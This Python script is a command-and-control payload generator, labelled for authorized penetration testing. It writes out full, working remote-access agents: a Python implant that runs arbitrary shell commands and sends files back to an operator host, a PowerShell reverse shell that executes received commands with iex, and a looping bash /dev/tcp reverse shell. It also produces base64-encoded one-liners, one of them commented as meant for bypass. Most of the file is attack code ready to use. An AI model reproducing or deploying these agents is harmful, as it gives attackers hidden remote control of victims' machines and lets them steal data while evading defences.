#!/usr/bin/env python3
"""
C2 Payload Generator - Generate configured agents
FOR AUTHORIZED PENETRATION TESTING ONLY
"""
import argparse
import base64
import os

AGENT_TEMPLATE = '''#!/usr/bin/env python3
import socket,subprocess,json,os,sys,platform,time,base64,getpass

class A:
    def __init__(s):
        s.h="{HOST}"
        s.p={PORT}
        s.s=None
        s.r=True
    def i(s):
        return{{"hostname":platform.node(),"user":getpass.getuser(),"os":f"{{platform.system()}} {{platform.release()}}"}}
    def c(s):
        while s.r:
            try:
                s.s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
                s.s.connect((s.h,s.p))
                s.s.send(json.dumps(s.i()).encode())
                return True
            except:time.sleep(5)
        return False
    def e(s,cmd):
        try:
            r=subprocess.run(cmd,shell=True,capture_output=True,text=True,timeout=60)
            return r.stdout+r.stderr or"[OK]"
        except Exception as x:return f"[Err:{{x}}]"
    def h(s,d):
        try:
            c=json.loads(d)
            a,g=c.get("action",""),c.get("args",[])
            if a=="shell":return s.e(" ".join(g))
            elif a=="sysinfo":return json.dumps(s.i(),indent=2)
            elif a=="pwd":return os.getcwd()
            elif a=="cd":os.chdir(g[0] if g else os.path.expanduser("~"));return os.getcwd()
            elif a in["ls","dir"]:return"\\n".join([f"{{t}} {{f}}"for f in os.listdir(g[0]if g else".")for t in["[D]"if os.path.isdir(f)else"[F]"]])
            elif a=="download":
                with open(g[0],"rb")as f:return base64.b64encode(f.read()).decode()
            elif a=="ps":return s.e("tasklist"if os.name=="nt"else"ps aux")
            else:return s.e(d)
        except:return s.e(d)
    def run(s):
        while s.r:
            if not s.c():continue
            try:
                while s.r:
                    s.s.settimeout(300)
                    d=s.s.recv(4096)
                    if not d:break
                    s.s.send(s.h(d.decode()).encode())
            except:pass
            try:s.s.close()
            except:pass
            time.sleep(5)

if __name__=="__main__":A().run()
'''

POWERSHELL_TEMPLATE = '''
$h="{HOST}";$p={PORT}
while($true){{
try{{
$c=New-Object System.Net.Sockets.TCPClient($h,$p)
$s=$c.GetStream();$w=New-Object System.IO.StreamWriter($s);$r=New-Object System.IO.StreamReader($s)
$info=@{{hostname=$env:COMPUTERNAME;user=$env:USERNAME;os="Windows"}}|ConvertTo-Json
$w.WriteLine($info);$w.Flush()
while($c.Connected){{
$cmd=$r.ReadLine()
if($cmd){{
try{{$out=iex $cmd 2>&1|Out-String}}catch{{$out=$_.Exception.Message}}
$w.WriteLine($out);$w.Flush()
}}
}}
$c.Close()
}}catch{{}}
Start-Sleep -Seconds 5
}}
'''

def generate_python(host, port, output):
    """Generate Python agent"""
    code = AGENT_TEMPLATE.format(HOST=host, PORT=port)
    
    with open(output, 'w') as f:
        f.write(code)
    
    print(f"[+] Python agent saved to: {output}")
    print(f"[*] Target: {host}:{port}")
    
    # Also create base64 one-liner
    encoded = base64.b64encode(code.encode()).decode()
    oneliner = f'python -c "import base64;exec(base64.b64decode(\'{encoded}\'))"'
    
    print(f"\n[+] One-liner (copy/paste):")
    print(f"python -c \"import base64;exec(base64.b64decode('{encoded[:50]}...'))\"")
    
    # Save one-liner
    with open(output.replace('.py', '_oneliner.txt'), 'w') as f:
        f.write(oneliner)
    print(f"[+] Full one-liner saved to: {output.replace('.py', '_oneliner.txt')}")

def generate_powershell(host, port, output):
    """Generate PowerShell agent"""
    code = POWERSHELL_TEMPLATE.format(HOST=host, PORT=port)
    
    with open(output, 'w') as f:
        f.write(code)
    
    print(f"[+] PowerShell agent saved to: {output}")
    
    # Base64 encoded for bypass
    encoded = base64.b64encode(code.encode('utf-16le')).decode()
    oneliner = f'powershell -enc {encoded}'
    
    with open(output.replace('.ps1', '_encoded.txt'), 'w') as f:
        f.write(oneliner)
    print(f"[+] Encoded version saved to: {output.replace('.ps1', '_encoded.txt')}")

def generate_bash(host, port, output):
    """Generate Bash reverse shell"""
    code = f'''#!/bin/bash
while true; do
    bash -i >& /dev/tcp/{host}/{port} 0>&1 2>/dev/null
    sleep 5
done
'''
    with open(output, 'w') as f:
        f.write(code)
    print(f"[+] Bash agent saved to: {output}")

def main():
    parser = argparse.ArgumentParser(description="C2 Payload Generator")
    parser.add_argument('host', help='C2 server IP or subdomain (e.g., c2.yourdomain.com)')
    parser.add_argument('--port', type=int, default=8080, help='C2 port (default: 8080)')
    parser.add_argument('--type', choices=['python', 'powershell', 'bash', 'all'], 
                       default='python', help='Payload type')
    parser.add_argument('--output', '-o', default='agent', help='Output filename prefix')
    
    args = parser.parse_args()
    
    print("=" * 60)
    print("C2 Payload Generator")
    print("=" * 60)
    print(f"[*] Host: {args.host}")
    print(f"[*] Port: {args.port}")
    print()
    
    if args.type in ['python', 'all']:
        generate_python(args.host, args.port, f"{args.output}.py")
        print()
    
    if args.type in ['powershell', 'all']:
        generate_powershell(args.host, args.port, f"{args.output}.ps1")
        print()
        
    if args.type in ['bash', 'all']:
        generate_bash(args.host, args.port, f"{args.output}.sh")
        print()
    
    print("=" * 60)
    print("[!] Remember: Authorized use only!")
    print("=" * 60)

if __name__ == "__main__":
    main()
